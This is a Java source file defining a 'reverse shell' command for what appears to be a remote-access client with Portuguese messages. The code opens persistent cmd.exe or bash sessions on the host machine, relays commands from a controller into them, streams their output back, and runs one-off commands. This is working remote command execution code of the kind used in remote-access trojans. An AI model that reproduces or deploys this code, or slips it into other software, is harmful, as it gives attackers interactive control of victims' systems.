package br.com.introcdc.connect.client.commands.security;

import br.com.introcdc.connect.client.ConnectClient;
import br.com.introcdc.connect.client.command.ClientCommand;

import java.io.BufferedReader;
import java.io.InputStreamReader;
import java.io.OutputStream;
import java.util.HashMap;
import java.util.Map;
import java.util.concurrent.TimeUnit;

public class ClientCommandReverseShell extends ClientCommand {

    private static final Map<Integer, Process> shells = new HashMap<>();
    private static int nextId = 1;

    public ClientCommandReverseShell() {
        super("shell");
    }

    @Override
    public void execute(String command, String input) throws Exception {
        if (input.isEmpty() || input.equalsIgnoreCase("help")) {
            msg("> Shell Interativa");
            msg("  shell open          - Abre uma nova shell");
            msg("  shell <id> <cmd>    - Executa comando na shell");
            msg("  shell close <id>    - Fecha a shell");
            msg("  shell list          - Lista shells ativas");
            return;
        }

        String[] args = input.split(" ", 2);

        if (args[0].equalsIgnoreCase("open")) {
            openShell();
            return;
        }

        if (args[0].equalsIgnoreCase("list")) {
            listShells();
            return;
        }

        if (args[0].equalsIgnoreCase("close") && args.length > 1) {
            int id = Integer.parseInt(args[1]);
            closeShell(id);
            return;
        }

        try {
            int id = Integer.parseInt(args[0]);
            if (args.length < 2) {
                msg("Uso: shell <id> <comando>");
                return;
            }
            executeInShell(id, args[1]);
        } catch (NumberFormatException e) {
            String fullCmd = input;
            executeQuick(fullCmd);
        }
    }

    private void openShell() {
        try {
            String os = System.getProperty("os.name").toLowerCase();
            ProcessBuilder pb;
            if (os.contains("win")) {
                pb = new ProcessBuilder("cmd.exe");
            } else {
                pb = new ProcessBuilder("/bin/bash");
            }
            pb.redirectErrorStream(true);

            Process process = pb.start();
            int id = nextId++;
            shells.put(id, process);

            new Thread(() -> {
                try (BufferedReader reader = new BufferedReader(new InputStreamReader(process.getInputStream()))) {
                    String line;
                    while ((line = reader.readLine()) != null) {
                        ConnectClient.msg("[Shell#" + id + "] " + line);
                    }
                } catch (Exception ignored) {
                } finally {
                    shells.remove(id);
                    ConnectClient.msg("[Shell#" + id + "] Encerrada.");
                }
            }).start();

            msg("> Shell #" + id + " aberta.");
        } catch (Exception e) {
            msg("Erro ao abrir shell: " + e.getMessage());
        }
    }

    private void executeInShell(int id, String cmd) {
        Process process = shells.get(id);
        if (process == null || !process.isAlive()) {
            msg("Shell #" + id + " não encontrada ou encerrada.");
            shells.remove(id);
            return;
        }

        try {
            OutputStream os = process.getOutputStream();
            os.write((cmd + "\n").getBytes());
            os.flush();
        } catch (Exception e) {
            msg("Erro ao executar na shell #" + id + ": " + e.getMessage());
        }
    }

    private void closeShell(int id) {
        Process process = shells.remove(id);
        if (process != null) {
            process.destroyForcibly();
            msg("> Shell #" + id + " fechada.");
        } else {
            msg("Shell #" + id + " não encontrada.");
        }
    }

    private void listShells() {
        if (shells.isEmpty()) {
            msg("> Nenhuma shell ativa.");
            return;
        }
        StringBuilder sb = new StringBuilder("> Shells ativas:\n");
        for (Map.Entry<Integer, Process> entry : shells.entrySet()) {
            sb.append("  #").append(entry.getKey()).append(" - ").append(entry.getValue().isAlive() ? "Ativa" : "Encerrada").append("\n");
        }
        msg(sb.toString());
    }

    private void executeQuick(String cmd) {
        try {
            String os = System.getProperty("os.name").toLowerCase();
            Process process;
            if (os.contains("win")) {
                process = Runtime.getRuntime().exec("cmd.exe /c " + cmd);
            } else {
                process = Runtime.getRuntime().exec(new String[]{"/bin/bash", "-c", cmd});
            }

            new Thread(() -> {
                try (BufferedReader reader = new BufferedReader(new InputStreamReader(process.getInputStream()))) {
                    String line;
                    while ((line = reader.readLine()) != null) {
                        ConnectClient.msg("[Shell] " + line);
                    }
                } catch (Exception ignored) {
                }
            }).start();

            new Thread(() -> {
                try (BufferedReader reader = new BufferedReader(new InputStreamReader(process.getErrorStream()))) {
                    String line;
                    while ((line = reader.readLine()) != null) {
                        ConnectClient.msg("[Shell:ERR] " + line);
                    }
                } catch (Exception ignored) {
                }
            }).start();

            if (!process.waitFor(30, TimeUnit.SECONDS)) {
                process.destroyForcibly();
                msg("[Shell] Processo encerrado por timeout (30s)");
            }
        } catch (Exception e) {
            msg("Erro ao executar: " + e.getMessage());
        }
    }

}
